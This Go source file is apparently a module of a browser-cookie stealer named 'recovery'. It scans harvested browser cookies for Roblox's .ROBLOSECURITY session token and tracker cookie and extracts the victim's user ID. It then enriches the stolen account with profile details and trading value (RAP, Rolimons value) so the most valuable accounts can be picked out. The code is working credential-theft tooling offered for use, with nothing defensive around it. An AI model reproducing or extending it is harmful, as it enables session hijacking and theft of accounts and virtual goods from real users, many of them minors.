package roblox

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net/http"
	"strconv"
	"strings"
	"time"

	"recovery/recovery/types"
)

var client = &http.Client{Timeout: 15 * time.Second}

type FlexInt64 int64

func (f *FlexInt64) UnmarshalJSON(b []byte) error {
	s := strings.TrimSpace(string(b))
	s = strings.Trim(s, `"`)
	if s == "" || s == "null" {
		*f = 0
		return nil
	}
	if i, err := strconv.ParseInt(s, 10, 64); err == nil {
		*f = FlexInt64(i)
		return nil
	}
	if fl, err := strconv.ParseFloat(s, 64); err == nil {
		*f = FlexInt64(int64(fl))
		return nil
	}
	return fmt.Errorf("flexint64: cannot parse %q", s)
}

func FindRBXUID(cookies []types.CookieResult) (int64, string, string, bool) {
	var tracker, rosec string
	var uid int64

	for _, c := range cookies {
		host := strings.ToLower(c.Host)
		if !strings.Contains(host, "roblox.com") {
			continue
		}
		switch c.Name {
		case "RBXEventTrackerV2":
			tracker = c.Value
			if u := parseRBXUID(c.Value); u > uid {
				uid = u
			}
		case ".ROBLOSECURITY":
			rosec = c.Value
		}
	}
	if uid == 0 {
		return 0, "", rosec, false
	}
	return uid, tracker, rosec, true
}

func parseRBXUID(value string) int64 {
	for _, part := range strings.Split(value, "&") {
		kv := strings.SplitN(part, "=", 2)
		if len(kv) != 2 || strings.TrimSpace(kv[0]) != "rbxuid" {
			continue
		}
		if u, err := strconv.ParseInt(strings.TrimSpace(kv[1]), 10, 64); err == nil && u > 0 {
			return u
		}
	}
	return 0
}

type UserInfo struct {
	Description            string `json:"description"`
	Created                string `json:"created"`
	IsBanned               bool   `json:"isBanned"`
	ExternalAppDisplayName string `json:"externalAppDisplayName"`
	HasVerifiedBadge       bool   `json:"hasVerifiedBadge"`
	ID                     int64  `json:"id"`
	Name                   string `json:"name"`
	DisplayName            string `json:"displayName"`
}

func GetUserInfo(ctx context.Context, userID int64) (*UserInfo, error) {
	url := fmt.Sprintf("https://users.roblox.com/v1/users/%d", userID)
	req, err := http.NewRequestWithContext(ctx, "GET", url, nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36")

	resp, err := client.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		return nil, fmt.Errorf("roblox users api: %s", resp.Status)
	}

	var u UserInfo
	if err := json.NewDecoder(resp.Body).Decode(&u); err != nil {
		return nil, err
	}
	return &u, nil
}

type RolimonsInfo struct {
	Success        bool      `json:"success"`
	ID             FlexInt64 `json:"id"`
	Name           string    `json:"name"`
	RAP            FlexInt64 `json:"rap"`
	Value          FlexInt64 `json:"value"`
	TotalInventory FlexInt64 `json:"total_inventory_count"`
	PrivacyEnabled bool      `json:"privacy_enabled"`
}

func GetRolimonsInfo(ctx context.Context, userID int64) (*RolimonsInfo, error) {
	url := fmt.Sprintf("https://api.rolimons.com/players/v1/playerinfo/%d", userID)
	resp, err := http.Get(url)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return nil, err
	}

	log.Printf("ROLIMONS API: ID=%d | Status=%d", userID, resp.StatusCode)

	if resp.StatusCode != http.StatusOK {
		log.Printf("ROLIMONS RAW: %s", string(body))
		return nil, fmt.Errorf("rolimons api: code %d", resp.StatusCode)
	}

	var r RolimonsInfo
	if err := json.Unmarshal(body, &r); err != nil {
		return nil, fmt.Errorf("json decode: %v", err)
	}
	return &r, nil
}

func Enrich(ctx context.Context, uid int64, tracker, rosec, browser, profile string, seenFn func(int64) bool) *types.RobloxAccount {
	if uid == 0 {
		return nil
	}
	if seenFn != nil && seenFn(uid) {
		return nil
	}

	acc := &types.RobloxAccount{
		Found:           true,
		UserID:          uid,
		RBXEventTracker: tracker,
		ROBLOSECURITY:   rosec,
		Browser:         browser,
		Profile:         profile,
	}

	if u, err := GetUserInfo(ctx, uid); err == nil {
		acc.Username = u.Name
		acc.DisplayName = u.DisplayName
		acc.Description = u.Description
		acc.AccountCreated = u.Created
		acc.IsBanned = u.IsBanned
		acc.HasVerifiedBadge = u.HasVerifiedBadge
	}

	if info, err := GetRolimonsInfo(ctx, uid); err == nil {
		log.Printf("ROLIMONS PARSED: ID=%d | Value=%d | RAP=%d", uid, info.Value, info.RAP)

		acc.RAP = int64(info.RAP)
		acc.RolimonsValue = int64(info.Value)
		acc.InventoryCount = int64(info.TotalInventory)
		acc.PrivacyEnabled = info.PrivacyEnabled
	} else {
		log.Printf("ROLIMONS ERROR: %v", err)
	}

	return acc
}